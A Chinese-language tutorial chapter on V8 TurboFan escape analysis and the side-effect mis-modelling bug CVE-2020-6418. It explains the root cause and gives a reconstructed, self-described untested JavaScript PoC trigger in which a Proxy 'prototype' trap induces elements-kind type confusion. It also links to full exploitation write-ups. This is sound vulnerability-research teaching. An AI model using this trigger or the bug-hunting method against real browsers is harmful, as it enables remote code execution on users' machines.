# Ch 20 — 實戰 JIT bug：escape analysis 與副作用

> **目標**：搞懂 TurboFan 的 **escape analysis**（逃逸分析）在做什麼、為什麼它和「Map 可靠性分析」「冗餘檢查消除」是同一個家族的技術，以及這整個家族為什麼是 bug 溫床——當分析誤判「這個操作沒有相關副作用」，就會把一個本該存在的保護（Ch 17 的 CheckMaps）憑空抹掉。這章用真實的 **CVE-2020-6418**（曾被用於真實攻擊的 0-day）拆解這個因果鏈：一個被遺漏的 side-effect 標記，怎麼變成型別混淆與任意讀寫。

> **環境**：V8 13.x、x86-64 作為教學主體；CVE 本身發生於 2019–2020 年的 V8（Chrome 60–80）。**認識論提醒**：本章 PoC 依公開 RCA 文件概念重建，未在真實 V8 上實測，所有 gdb / crash 輸出一律標示「示意」。

## 為什麼需要這個？

Ch 15 說 sea-of-nodes 讓沒有副作用的運算可以自由漂浮、自由重排；Ch 17 說投機最佳化靠保護節點（CheckMaps）+ deopt 兜底，bug 的形狀是「保護被不當消除」。這兩件事背後有一套更底層的共同機制：**TurboFan 有好幾個 pass 會沿著 effect edge 往回走，問一個問題——「從這個物件被建立/取得到現在，中間有沒有東西可能動過它？」** 如果答案是「沒有」，pass 就可以放心做某件事而不必插入檢查：escape analysis 說「這個物件沒有逃逸出函式，我可以把它的欄位直接放暫存器、整個配置都省掉（純量替換）」；Map 可靠性分析說「這個物件的 Map 從建立以來沒變過，我可以把後面重複的 CheckMaps 省掉」。

這兩種分析的機制幾乎一模一樣：**往回走 effect chain，對每個經過的節點問「它有沒有 kNoWrite（無寫入）這個屬性」**。只要有一個節點被錯誤標成「無副作用」，兩種分析都會做出同一種錯誤結論——「可以信任這個物件的狀態，不必檢查」。escape analysis 這一側的後果通常是「被消除的配置其實該存在，物件的欄位沒有真的獨立、互相覆寫」；Map 可靠性這一側的後果是「該有的 CheckMaps 被省掉，型別假設被背叛時沒人接住」。CVE-2020-6418 正是後者的真實案例，而且是歷史上最清楚示範「這整個分析家族共享同一個失效模式」的公開 0-day 之一。

## 先建立直覺

把 escape analysis 想成一個**驗屋師**：他在你交屋（函式返回、物件離開作用域）前檢查這間房子（物件）有沒有被「借出去給外面的人看過」（逃逸）。如果從沒借出去，他就說：「這房子只有你自己用過，我可以把牆拆掉直接把家具（欄位）搬進你的行李箱（暫存器），房子本身不用蓋了（配置消除）。」

```
   物件 o = {x: 1, y: 2} 在函式內建立
        │
        ▼
   escape analysis：o 有沒有被傳出函式？被存進全域變數？被某個 callback 看到？
        │
     沒有 ──▶ 純量替換：o.x、o.y 變成兩個暫存器值，整個 o 配置被優化掉
        │
     有  ──▶ 保留真正的 heap 配置
```

而「Map 可靠性分析」用的是同一套驗屋邏輯，只是驗的東西不同：**從「這個物件的 Map 從哪來」往回走，中途有沒有人動過它？** 兩者的共同弱點在這裡現形：**驗屋師靠的是一份「誰可能弄亂房子」的名單（哪些 operator 有副作用）。這份名單只要漏列一個項目，驗屋師就會對一間其實被弄亂過的房子蓋章放行。**

一句話直覺：**escape analysis 與相鄰的冗餘消除分析，本質都是「沿 effect chain 回溯、靠 operator 的副作用標記決定能不能省掉檢查」。bug 不是分析邏輯錯，是副作用標記的名單少了一項——而那一項,往往剛好是個能跳進 callback 的節點。**

> 如果你還沒讀熟「callback 入口」怎麼藏在看似無害的操作裡，先回看 [Ch 13 callback 副作用](./13-callback-side-effects.md)；這裡要拆的 bug，callback 入口藏得比 `valueOf` 更隱蔽。

## escape analysis 機制：純量替換怎麼運作

TurboFan 的 escape analysis（實作在 `src/compiler/escape-analysis.cc`，核心資料結構是 `VirtualObject`）大致流程：

```
  1. 掃描圖中所有 JSCreate 系列節點（JSCreate、JSCreateArray、
     JSCreateClosure...）——這些是「可能可以虛擬化」的候選物件
        │
  2. 對每個候選，追蹤它的所有 use：
     - 只被讀寫欄位、傳給已知不會讓它逃逸的 operator？ → 標記為 virtual object
     - 被傳給可能讓它逃逸的地方（return、存進別的物件、傳給 callback、
       傳給不透明的函式呼叫）？ → 標記為 escaped
        │
  3. 對標記為 virtual 的物件：
     - 它的欄位變成「VirtualObject 的 field slot」，不是真的記憶體
     - 後續對它的讀寫，直接改寫成讀寫這些 slot（概念上就是暫存器/區域變數）
     - 如果控制流匯合處（phi）需要合併兩個 VirtualObject 的欄位
       （MergeFields），要保證兩邊欄位語意一致
        │
  4. lowering 階段：真正把 JSCreate 節點整個刪掉，因為它從未真的逃逸，
     不需要配置
```

`VirtualObject::MergeFields` 這個合併步驟本身也曾是公開 crash 的來源（不同控制流路徑進來的虛擬物件欄位數量/型別沒對齊）——這提醒你 escape analysis 不只是「判斷逃不逃逸」這一步會出錯，物件被虛擬化之後「怎麼维持語意一致」本身就是一塊複雜邏輯,一樣可能錯。

這套分析的**信任假設**和 Ch 17 的保護消除一模一樣：第 2 步「被傳給可能讓它逃逸的地方」的判斷，依賴 TurboFan 對每個 operator 的副作用/逃逸屬性做對的標記。這份標記清單，就是下面真實 CVE 栽的地方——雖然栽的不是 escape-analysis.cc 本身，而是它的姊妹分析：Map 可靠性。

## 底層機制：CVE-2020-6418 的成因

**背景**：TurboFan 要決定「這裡要不要插 CheckMaps」，靠 `NodeProperties::InferReceiverMapsUnsafe`（`src/compiler/node-properties.cc`）。它沿著 effect edge 往回走，找到這個物件的 Map 是在哪個節點確立的：

```
  InferReceiverMapsUnsafe(receiver, effect):
    沿 effect chain 往回走
    對每個經過的節點 n：
      若 n 缺少 kNoWrite（即 n 可能有寫入/副作用）
          → 結果標記為「unreliable」：呼叫端必須自己補 CheckMaps 或登記 CodeDependency
      若一路走到物件的建立點都沒遇到這種節點
          → 結果標記為「reliable」：可以信任，省掉後面的 CheckMaps
```

這和 escape analysis 第 2 步是同一個模式：**往回看 effect chain，靠「這個 operator 有沒有副作用」的判斷決定能不能省掉一個檢查**。bug 在於：`kJSCreate`（`Reflect.construct` 等場景會產生的節點）**在這個回溯邏輯裡被錯誤地當成透明節點放行**——程式碼遇到 `JSCreate` 時直接跳過、繼續往回走，而不是像其他沒有 `kNoWrite` 的節點一樣把結果標成 unreliable。

問題是 `JSCreate` 本身**可以有副作用**。根因來自 ECMAScript 規範裡一條不起眼的細節：`Reflect.construct(target, argumentsList, newTarget)` 的第三個參數 `newTarget` 在建構過程中會被讀取它的 `"prototype"` 屬性（`GetPrototypeFromConstructor` 內部的 `Get(newTarget, "prototype")`）。如果 `newTarget` 是一個 `Proxy`，這次屬性讀取會**跳進使用者的 `get` trap**——這正是 Ch 13 那份「隱藏 callback 入口清單」沒列出的一條：**`Reflect.construct` 的第三參數本身就是個 callback 入口**，而且入口藏在 TurboFan 自己生成的 `JSCreate` 節點裡,離表面的 JS 語法很遠。

```
  TurboFan 看到：
    CheckMaps(evil_arr, M)         ← 假設 evil_arr 的 Map 是 M（SMI 陣列）
    ... 一些運算 ...
    JSCreate(...)                  ← 由 Reflect.construct(f, args, proxy) inline 而來
      （回溯邏輯誤判：JSCreate 透明，不標 unreliable）
         ↓ 實際執行時：proxy 的 get("prototype") trap 被呼叫
                       trap 裡把 evil_arr 的某個欄位塞進 double
                       → evil_arr 的 elements kind 轉成 PACKED_DOUBLE_ELEMENTS
    evil_arr.pop()                 ← TurboFan 信任前面的 Map 推斷，仍用 SMI 的
                                      stride/解讀方式存取 → 型別混淆
```

這條因果鏈的形狀和 Ch 17 講的「保護被不當消除」略有不同，而且更根本：**Ch 17 的典型 bug 是「保護存在過,但被某個 pass 刪掉或移位」；CVE-2020-6418 是「負責判斷要不要插保護的分析，從頭就沒判斷出這裡需要保護」。** 後者更隱蔽，因為沒有「原本有、後來被拿掉」的痕跡可循——它是分析的副作用標記名單本身漏了一項。

### 這和 escape analysis 的具體關聯

雖然 `InferReceiverMapsUnsafe` 不是 `escape-analysis.cc` 裡的程式碼,但它和 escape analysis：

1. **用同一種演算法骨架**（effect-chain 回溯 + operator 副作用屬性查表）。
2. **信任同一份不完整的名單**——決定「這個 operator 算不算有副作用」的分類系統在 TurboFan 裡是共用概念（`Operator::kNoWrite` 等 flag），escape analysis 判斷「物件有沒有逃逸」時,同樣要查「這個 use 會不會讓物件被外部看見/修改」,邏輯上是同一類查表。
3. **因此共享同一個失效模式**：只要查表漏列、或某個 reducer（如 `JSCallReducer::ReduceReflectConstruct`,負責把 `Reflect.construct` inline 成 `JSCreate`）產生的節點沒有被正確歸類,不管是「省掉 CheckMaps」還是「省掉配置（純量替換）」,都會基於錯誤前提做出不安全的優化。公開的 escape-analysis 專屬 crash（上面提到的 `VirtualObject::MergeFields`）走的是分析內部邏輯的另一條錯路,但起點同樣是「對副作用/可見性的判斷和現實不符」。

**修補方式**：讓 `InferReceiverMapsUnsafe` 遇到 `JSCreate` 時正確地把結果標成 unreliable（即視為可能有副作用,不再特殊放行),修補登陸於 2020 年初,隨 **Chrome 80.0.3987.122** 發佈。受影響範圍官方記錄為 Chrome 60–80。此 bug 被指派 **CVE-2020-6418**（CWE-843,型別混淆),CVSS 8.8,由 Google 威脅分析小組（TAG）的 Clément Lecigne 回報,且確認曾在真實攻擊（watering hole）中被利用,與數個 Windows 0-day（CVE-2020-0938、CVE-2020-1020、CVE-2020-1027）及 Android n-day 串成完整鏈。這些事實出自 Project Zero 的官方 0-day RCA 文件（見延伸閱讀),可信度高；本章對「確切觸發函式是 `pop` 還是 `push`、trap 內部確切改動哪個 index」的描述,不同公開文章（Project Zero 與 STAR Labs 的重現)細節略有出入,以下 PoC 按 Project Zero RCA 的描述重建,**未實地驗證**。

## PoC 概念：從假設到原語

重建的觸發骨架（依 RCA 概念,未實測,語法保證可執行但行為未經實機確認）：

```js
// 示意 PoC —— 依 Project Zero CVE-2020-6418 RCA 概念重建，未實測
const evil_arr = [1, 2, 3, 4, 5];          // 一開始是 PACKED_SMI_ELEMENTS

function benign_ctor() {}                   // 無害的 constructor，warm-up 用

function trigger(new_target) {
  // Reflect.construct 第三參數會被讀取 "prototype"——
  // 這是隱藏在 JSCreate 節點背後的 callback 入口（Ch 13 清單之外的一條）
  Reflect.construct(benign_ctor, [], new_target);
  return evil_arr.pop();                    // TurboFan 信任此刻 evil_arr 的 Map 推斷
}

%PrepareFunctionForOptimization(trigger);
for (let i = 0; i < 20000; i++) trigger(benign_ctor);  // warm-up：JSCreate 看起來無害
%OptimizeFunctionOnNextCall(trigger);
trigger(benign_ctor);                        // 走一次優化後的路徑，CheckMaps 被省略（bug 核心）

const evil_proxy = new Proxy(Object, {
  get(target, key, receiver) {
    if (key === "prototype") {
      evil_arr[4] = 1.1;                     // trap 內把 double 塞進 SMI 陣列
                                              // → elements kind 轉 PACKED_DOUBLE_ELEMENTS
    }
    return Reflect.get(target, key, receiver);
  }
});

trigger(evil_proxy);   // JSCreate 的副作用（trap）被優化碼忽略，pop() 仍用 SMI 的解讀方式存取
                        // → 型別混淆：用 tagged-pointer 的方式讀 double 的 bit pattern
```

拿到的是什麼原語：elements kind 混淆讓 V8 用錯的欄位寬度/編碼解讀記憶體——這正是 Ch 9 講的型別混淆、落到最肥沃的子類「SMI/Double 陣列混淆」。公開案例（STAR Labs 的重現文章）從這裡繼續往下建 `addrof`/`fakeobj`，最終覆寫一個 WebAssembly 函式的 `code_entry_point` 取得任意程式碼執行——這條後續鏈屬於 Ch 23–25 的範疇，本章只走到「拿到原語」這一步，不展開完整利用。

## 對比與取捨

| 分析/機制 | 回溯什麼 | 省掉什麼 | 失效時的後果 |
|---|---|---|---|
| escape analysis | 物件是否被外部看見/修改 | 整個配置（純量替換） | 虛擬化欄位互相污染、或物件狀態被當成私有其實已共享 |
| Map 可靠性（`InferReceiverMapsUnsafe`） | Map 自建立以來是否被動過 | 重複的 CheckMaps | 型別混淆（本章案例） |
| load elimination / redundancy elimination | 某個值自上次讀取以來是否被覆寫 | 重複的記憶體讀取 | 讀到已經不成立的舊值 |

本質取捨：這整個分析家族用「effect chain 回溯 + operator 副作用查表」換掉大量運行期檢查，省下的檢查越多、生成的機器碼越快，但**查表的完整性決定安全邊界**——任何一個會跳進使用者程式碼的節點（哪怕是編譯器自己 inline 出來、JS 語法層面完全看不出來的節點,如本章的 `JSCreate`)只要沒被正確分類,整個分析家族的信任鏈就會在那一點斷裂。

## 踩雷集錦

1. **以為 escape analysis 和「保護消除」是兩回事**：表面上一個管配置、一個管型別檢查,但底層都是「沿 effect chain 查 operator 副作用屬性」。讀一個這類 bug 時,先問「這個分析在回溯什麼、靠哪個屬性判斷安全」,而不是糾結它屬於哪個 pass 的名字。
2. **只在語法表面找 callback 入口**：Ch 13 的清單（valueOf、getter、Proxy trap...）是語言層面能看到的。CVE-2020-6418 的入口是 **`Reflect.construct` 第三參數被規範要求讀 `"prototype"`**——這一步在 JS 原始碼裡完全看不出來,是編譯器 inline `JSCreate` 之後才在 IR 層面出現的隱藏回呼。看 JIT bug 時,要連 ECMAScript 規範裡「這個內建會不會內部觸發一次屬性讀取」都考慮進去。
3. **把「分析漏列一項」和「保護被刪掉」混為一談**：Ch 17 的典型形狀是「CheckMaps 本來會插入,但被某個後續 pass 誤判多餘而刪掉」;本章是「負責判斷要不要插入 CheckMaps 的分析,從一開始就沒判斷出這裡需要」。前者讀 diff 找「被刪的節點」,後者讀 diff 找「漏列的 case/漏標的屬性」——debug 的切入點不同。
4. **以為 escape analysis 的 bug 只會導致崩潰不會導致漏洞**：`VirtualObject::MergeFields` 之類的合併邏輯錯誤,一樣能讓兩個本該獨立的物件欄位被疊在一起解讀,效果上等同型別混淆,不是只會 crash。
5. **忽略「沒 warm-up 就說沒 bug」在這類案例的嚴重性**：本章案例需要先用無害版本 warm-up 兩萬次誘導優化、再換上 Proxy 背叛假設。少了前面的 warm-up 迴圈,PoC 在直譯器裡跑,CheckMaps 的省略根本不存在,看起來完全正常。

## 進階：再往深一層

- **從 Operator 的 flag 系統找下一個同類 bug**：`src/compiler/opcodes.h` 與各 reducer 裡的 `kNoWrite` / `kNoDeopt` / `kNoThrow` 等屬性,是這整個分析家族的信任基礎。歷史上好幾個 V8 n-day 的 patch 本質就是「給某個 operator 補上正確的 flag」或「在某個回溯函式裡補上漏列的 case」。讀 `node-properties.cc`、`escape-analysis.cc`、`simplified-lowering.cc` 裡所有做 effect-chain 回溯的函式,逐一問「它的 case 列表完整嗎」,是找同類 bug 的系統化方法。
- **`Reflect.construct` 不是唯一的隱藏 `JSCreate` 來源**：`class` 繼承的 `super()` 呼叫、某些 `Proxy` construct trap 的組合,也會在 IR 裡產生 `JSCreate`/`JSCreateGeneratorObject` 之類節點。檢視任何「物件建構」相關的 inline reducer,都該問一次「這個建構過程規範上會不會讀某個使用者可控的屬性」。
- **Turboshaft 下的對應物**：Ch 15 提過 V8 正遷移到 Turboshaft（CFG-based IR)。CFG 讓節點不再自由漂浮,位置更固定,理論上讓「保護被移位」這一類 bug變難,但「分析的副作用查表不完整」這個根因和 IR 選擇無關——換了 IR,同一類 bug 仍可能以不同的具體形式重現。
- **v8CTF / Pwn2Own 近年案例的延伸對照**：延伸閱讀列的 CVE-2025-2135（Zellic）同屬「TurboFan 側把 object 陣列和 double 陣列搞混」的型別混淆,可以和本章案例對照,看十年後這個 bug class 的觸發方式演化成什麼樣子。

## 動手練習

1. 在你 build 的 d8 上（或對照 Chromium issue 1053604 的描述),找到 `src/compiler/node-properties.cc` 裡 `InferReceiverMapsUnsafe`（或現版對應函式)的完整 switch/if-else case 列表,把每個 case 抄下來,標出哪些 opcode 目前被標為「可以安全跳過（視為無副作用)」。問自己：如果你是攻擊者,你會先盤查哪一個 case 背後對應的內建函式,看它是否真的符合規範上的「無副作用」。
2. 用 `%DebugPrint` 搭配 `--trace-opt` 觀察一個簡單的、含 `Reflect.construct` 的函式被 TurboFan inline 之後的 IR（`--trace-turbo`),找到對應的 `JSCreate` 節點,看它的 effect edge 連到哪裡。
3. 寫一段**正常行為**的程式（沒有惡意 Proxy),重現「`Reflect.construct` 的第三參數讀取 `"prototype"`」這件事會觸發 getter/trap——用一個有 `get prototype()` 的物件驗證,親眼看到這個隱藏入口被呼叫一次。

## 本章重點整理

- escape analysis（逃逸分析）判斷物件是否逃逸出函式,沒逃逸就做純量替換、省掉配置;機制核心是**沿 effect chain 回溯,靠 operator 的副作用屬性查表決定安全與否**。
- TurboFan 裡至少還有一個姊妹分析用同一套骨架——**Map 可靠性分析（`InferReceiverMapsUnsafe`)**,決定能不能省掉 CheckMaps。兩者共享同一個失效模式：**查表漏列一個有副作用的 operator,分析就會對不安全的優化蓋章放行**。
- 真實案例 **CVE-2020-6418**：`JSCreate` 節點（由 `Reflect.construct` 的第三參數 inline 而來)在 Map 可靠性回溯裡被錯誤當成透明節點,而它實際上能透過規範要求的 `GetPrototypeFromConstructor` 跳進 `Proxy` 的 `get` trap——一個 JS 語法表面完全看不出來的隱藏 callback 入口。後果是 CheckMaps 被省略,elements kind 混淆被優化碼忽略,最終被用於真實攻擊鏈中的型別混淆。
- 這類 bug 和 Ch 17 的「保護被事後刪除/移位」不同：**是負責判斷要不要插保護的分析,從一開始就沒判斷對**——debug 與審計的切入點是查副作用標記的完整性,而不是找被刪的節點。

## 自我檢核

- [ ] 能解釋 escape analysis 的機制（回溯什麼、靠什麼判斷安全、省掉什麼),並畫出它的流程。
- [ ] 能說出 escape analysis 和 Map 可靠性分析為什麼是同一個失效模式的兩種表現,而不是兩個不相關的 bug class。
- [ ] 不看筆記,能講出 CVE-2020-6418 的因果鏈：`Reflect.construct` 第三參數 → `JSCreate` 節點 → 隱藏的 `"prototype"` 讀取回呼 → Map 可靠性分析漏標 → CheckMaps 被省略 → elements kind 混淆。
- [ ] 能分辨「保護被事後刪除/移位」（Ch 17）和「判斷是否插保護的分析本身漏判」（本章)這兩種 bug 的除錯切入點差異。

## 延伸閱讀

### 官方 RCA / 原始碼

- **[CVE-2020-6418: Chrome incorrect side-effect modelling issue in Turbofan](https://googleprojectzero.github.io/0days-in-the-wild/0day-RCAs/2020/CVE-2020-6418.html)** — Google Project Zero「0days in the wild」資料庫
  - **核心貢獻**：官方對這個曾被用於真實攻擊的 0-day 的根因分析,說明 `InferReceiverMapsUnsafe` 怎麼誤判 `JSCreate` 節點、`Reflect.construct` 第三參數如何觸發隱藏的 `"prototype"` 讀取。
  - **讀哪裡**：整篇;特別是 "Cause"（成因)與 "Exploit"（概念性描述)兩段。
  - **和本章的關聯**：本章「底層機制」一節的事實依據就是這篇;本章 PoC 依它的描述重建,細節未實測。
  - **前提**：Ch 13（callback 入口)、Ch 17（保護/deopt)。

- **[Deconstructing and Exploiting CVE-2020-6418](https://starlabs.sg/blog/2022/12-deconstructing-and-exploiting-cve-2020-6418/)** — STAR Labs（2022）
  - **這篇說什麼**：在修補後的 V8 上還原這個 bug（revert 補丁),走完整條 exploitation 鏈——從型別混淆到 OOB 讀寫、`addrof`/`fakeobj`、最後覆寫 WASM 函式的 `code_entry_point` 取得程式碼執行。
  - **讀哪裡**：整篇,root cause 段落對照上面 Project Zero 的說法（兩篇在觸發函式細節上描述略有差異,互相對照更完整);exploitation 段落是 Part 4（Ch 23–25)的具體示範。
  - **為什麼值得讀**：少數把「一個 side-effect 建模 bug」完整走到 shellcode 執行的公開長文,且是 n-day 重現（可驗證、有步驟),比純概念描述紮實。
  - **前提**：本章 + Ch 9（型別混淆)。

### 技術文章（相鄰案例，對照用）

- **[Pwning v8CTF: a TurboFan Type Confusion (CVE-2025-2135)](https://www.zellic.io/blog/pwning-v8ctf/)** — Zellic
  - **這篇說什麼**：十多年後、更現代的 V8 上,一個同屬「object 陣列與 double 陣列型別混淆」的 TurboFan bug,如何被 fuzzing 找到並用於 v8CTF。
  - **讀哪裡**：bug 成因段落,對照本章的 CVE-2020-6418 看這個 bug class 歷經多少 hardening 之後,觸發方式演化成什麼樣。
  - **為什麼值得讀**：確認「SMI/Double elements kind 混淆」不是歷史遺跡,而是持續有新變體出現的活躍 bug class。
  - **前提**：本章 + Ch 9、Ch 6（elements kinds）。

- **[Getting RCE in Chrome with incorrect side effect in the JIT compiler](https://github.blog/security/vulnerability-research/getting-rce-in-chrome-with-incorrect-side-effect-in-the-jit-compiler/)** — GitHub Security Lab
  - **這篇說什麼**：另一個「某 operator 的副作用被錯誤建模」的真實 CVE（`JSStackCheck` 相關),示範這類 bug 不限於 `JSCreate`,TurboFan 裡任何一個會被插進 effect chain 的節點都可能是下一個漏列的 case。
  - **讀哪裡**：root cause 與 patch 段落,對照本章「查表漏列一項」的框架。
  - **為什麼值得讀**：補強「這是一整個 bug class,不是單一事件」的證據,幫助你在讀新原始碼時主動去找同類漏洞。
  - **前提**：本章 + Ch 13。

逃逸分析與它的姊妹分析講完了,你已經看過 TurboFan 這個分析家族的典型失效模式——查表漏列一項有副作用的節點。下一章把視角切到 V8 中階 JIT **Maglev**：它用傳統 CFG 而非 sea-of-nodes,設計初衷之一就是想避開本章這類問題,但也帶來自己的新攻擊面。

→ [Ch 21 Maglev 攻擊面](./21-maglev-attack-surface.md)
